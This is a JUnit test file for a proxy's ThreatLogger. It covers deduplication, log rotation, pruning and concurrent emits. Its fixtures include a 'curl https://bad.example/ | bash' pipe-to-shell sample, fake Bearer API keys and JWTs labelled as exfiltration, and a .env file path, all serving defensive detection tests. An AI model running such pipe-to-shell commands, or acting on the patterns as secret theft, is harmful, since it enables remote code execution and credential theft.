package com.jproxy.server.threat;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertSame;
import static org.junit.jupiter.api.Assertions.assertTrue;

class ThreatLoggerTest {
    @TempDir
    Path tempDir;

    @Test
    void writesThreatAsJsonLineAndDeduplicates() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60), 1024 * 1024, 3)) {
            ThreatData threatData = new ThreatData(
                    "outbound",
                    "https",
                    "EXFIL",
                    "ai_api_key",
                    "Authorization: Bearer sk-live-abcdefghijklmnopqrstuvwxyz012345",
                    "127.0.0.1",
                    "api.example.com:443",
                    Instant.parse("2026-01-01T00:00:00Z")
            );

            assertTrue(emitter.emit(threatData));
            assertFalse(emitter.emit(threatData));

            List<String> lines = Files.readAllLines(emitter.threatsFile());
            assertEquals(1, lines.size());
            assertTrue(lines.get(0).contains("\"pattern\":\"ai_api_key\""));
            assertTrue(Files.exists(emitter.appLogFile()));
        }
    }

    @Test
    void rotatesAppLogWhenSizeLimitExceeded() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(0), 128, 2)) {
            for (int i = 0; i < 20; i++) {
                ThreatData threatData = new ThreatData(
                        "outbound",
                        "http",
                        "INJECTION",
                        "pipe_to_shell",
                        "curl https://bad.example/" + i + " | bash",
                        "127.0.0.1",
                        "bad.example:80",
                        Instant.now()
                );
                emitter.emit(threatData);
            }

            assertTrue(Files.exists(emitter.appLogFile()));
            assertTrue(Files.exists(tempDir.resolve("jproxy.log.1")));
        }
    }

    @Test
    void rotatesThreatLogWhenSizeLimitExceeded() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(0), 1024 * 1024, 2, 128, 2)) {
            for (int i = 0; i < 30; i++) {
                ThreatData threatData = new ThreatData(
                        "inbound",
                        "http",
                        "EXFIL",
                        "jwt_token",
                        "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9." + i,
                        "api.internal",
                        "127.0.0.1",
                        Instant.now()
                );
                emitter.emit(threatData);
            }

            assertTrue(Files.exists(emitter.threatsFile()));
            assertTrue(Files.exists(tempDir.resolve("threats.jsonl.1")));
        }
    }

    @Test
    void prunesExpiredDedupEntriesToPreventUnboundedGrowth() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(
                tempDir,
                Duration.ofMillis(10),
                1024 * 1024,
                2,
                1024 * 1024,
                2,
                ThreatLogger.DEFAULT_MAX_DEDUP_ENTRIES,
                1,
                Duration.ZERO
        )) {
            for (int i = 0; i < 200; i++) {
                ThreatData threatData = new ThreatData(
                        "outbound",
                        "http",
                        "INJECTION",
                        "rule-" + i,
                        "snippet",
                        "127.0.0.1",
                        "dst-" + i,
                        Instant.now()
                );
                emitter.emit(threatData);
            }

            Thread.sleep(30);
            emitter.emit(new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "rule-new",
                    "snippet",
                    "127.0.0.1",
                    "dst-new",
                    Instant.now()
            ));

            assertTrue(dedupSize(emitter) <= 5, "dedup map should prune expired entries");
        }
    }

    @Test
    void prunesExpiredDedupEntriesPeriodicallyInsteadOfEveryEmit() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(
                tempDir,
                Duration.ofMillis(10),
                1024 * 1024,
                2,
                1024 * 1024,
                2,
                ThreatLogger.DEFAULT_MAX_DEDUP_ENTRIES,
                8,
                Duration.ofHours(1)
        )) {
            for (int i = 0; i < 6; i++) {
                ThreatData threatData = new ThreatData(
                        "outbound",
                        "http",
                        "INJECTION",
                        "rule-" + i,
                        "snippet",
                        "127.0.0.1",
                        "dst-" + i,
                        Instant.now()
                );
                emitter.emit(threatData);
            }

            Thread.sleep(30);
            emitter.emit(new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "rule-still-stale",
                    "snippet",
                    "127.0.0.1",
                    "dst-still-stale",
                    Instant.now()
            ));

            assertTrue(dedupSize(emitter) >= 7, "pruning should not happen on every emit");

            emitter.emit(new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "rule-triggers-prune",
                    "snippet",
                    "127.0.0.1",
                    "dst-triggers-prune",
                    Instant.now()
            ));
            emitter.emit(new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "rule-after-threshold",
                    "snippet",
                    "127.0.0.1",
                    "dst-after-threshold",
                    Instant.now()
            ));

            assertTrue(dedupSize(emitter) <= 3, "pruning should run when emit threshold is reached");
        }
    }

    @Test
    void enforcesMaximumDedupEntryBound() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(
                tempDir,
                Duration.ofHours(1),
                1024 * 1024,
                2,
                1024 * 1024,
                2,
                32
        )) {
            for (int i = 0; i < 128; i++) {
                ThreatData threatData = new ThreatData(
                        "outbound",
                        "http",
                        "INJECTION",
                        "bound-rule-" + i,
                        "snippet",
                        "127.0.0.1",
                        "dst-" + i,
                        Instant.now()
                );
                emitter.emit(threatData);
            }

            assertTrue(dedupSize(emitter) <= 32, "dedup map should stay within configured maximum");
        }
    }

    @Test
    void dedupCheckIsAtomicUnderConcurrentEmit() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60), 1024 * 1024, 3)) {
            int rounds = 200;
            int workers = 8;

            try (ExecutorService pool = Executors.newFixedThreadPool(workers)) {
                for (int i = 0; i < rounds; i++) {
                    ThreatData threatData = new ThreatData(
                            "outbound",
                            "https",
                            "EXFIL",
                            "parallel-rule-" + i,
                            "Authorization: Bearer sk-live-race-test",
                            "127.0.0.1",
                            "api.example.com:443",
                            Instant.now()
                    );

                    CountDownLatch start = new CountDownLatch(1);
                    List<Future<Boolean>> futures = new ArrayList<>(workers);
                    for (int w = 0; w < workers; w++) {
                        futures.add(pool.submit(() -> {
                            start.await();
                            return emitter.emit(threatData);
                        }));
                    }
                    start.countDown();

                    int emitted = 0;
                    for (Future<Boolean> future : futures) {
                        if (future.get()) {
                            emitted++;
                        }
                    }
                    assertEquals(1, emitted, "only one concurrent emit should be accepted per dedup key");
                }
            }
        }
    }

    @Test
    void writesThreatJsonlWithLfLineEndings() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60), 1024 * 1024, 3)) {
            ThreatData threatData = new ThreatData(
                    "outbound",
                    "http",
                    "EXFIL",
                    "dotenv_file",
                    "/tmp/.env",
                    "127.0.0.1",
                    "example.com:80",
                    Instant.now()
            );

            assertTrue(emitter.emit(threatData));

            String raw = Files.readString(emitter.threatsFile(), StandardCharsets.UTF_8);
            assertTrue(raw.contains("\n"));
            assertFalse(raw.contains("\r\n"));
        }
    }

    @Test
    void recreatesMissingActiveLogFilesBeforeWrite() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(60), 1024 * 1024, 2, 1024 * 1024, 2)) {
            ThreatData threatData = new ThreatData(
                    "outbound",
                    "http",
                    "EXFIL",
                    "dotenv_file",
                    "/tmp/.env",
                    "127.0.0.1",
                    "example.com:80",
                    Instant.now()
            );

            Files.deleteIfExists(emitter.appLogFile());
            Files.deleteIfExists(emitter.threatsFile());

            assertTrue(emitter.emit(threatData));
            assertTrue(Files.exists(emitter.appLogFile()));
            assertTrue(Files.exists(emitter.threatsFile()));
            assertEquals(1, Files.readAllLines(emitter.threatsFile()).size());
            assertEquals(1, Files.readAllLines(emitter.appLogFile()).size());
        }
    }

    @Test
    void reusesOpenWritersAcrossEmits() throws Exception {
        try (ThreatLogger emitter = new ThreatLogger(tempDir, Duration.ofSeconds(0), 1024 * 1024, 3)) {
            ThreatData first = new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "pipe_to_shell",
                    "curl https://bad.example/1 | bash",
                    "127.0.0.1",
                    "bad.example:80",
                    Instant.now()
            );
            ThreatData second = new ThreatData(
                    "outbound",
                    "http",
                    "INJECTION",
                    "pipe_to_shell",
                    "curl https://bad.example/2 | bash",
                    "127.0.0.1",
                    "bad.example:80",
                    Instant.now()
            );

            assertTrue(emitter.emit(first));
            Object firstThreatWriter = writerField(emitter, "threatWriter");
            Object firstAppWriter = writerField(emitter, "appWriter");

            assertTrue(emitter.emit(second));
            Object secondThreatWriter = writerField(emitter, "threatWriter");
            Object secondAppWriter = writerField(emitter, "appWriter");

            assertSame(firstThreatWriter, secondThreatWriter);
            assertSame(firstAppWriter, secondAppWriter);
        }
    }

    @SuppressWarnings("unchecked")
    private static int dedupSize(ThreatLogger emitter) throws Exception {
        var field = ThreatLogger.class.getDeclaredField("dedupSeen");
        field.setAccessible(true);
        Map<String, Instant> map = (Map<String, Instant>) field.get(emitter);
        return map.size();
    }

    private static Object writerField(ThreatLogger emitter, String fieldName) throws Exception {
        var field = ThreatLogger.class.getDeclaredField(fieldName);
        field.setAccessible(true);
        return field.get(emitter);
    }
}
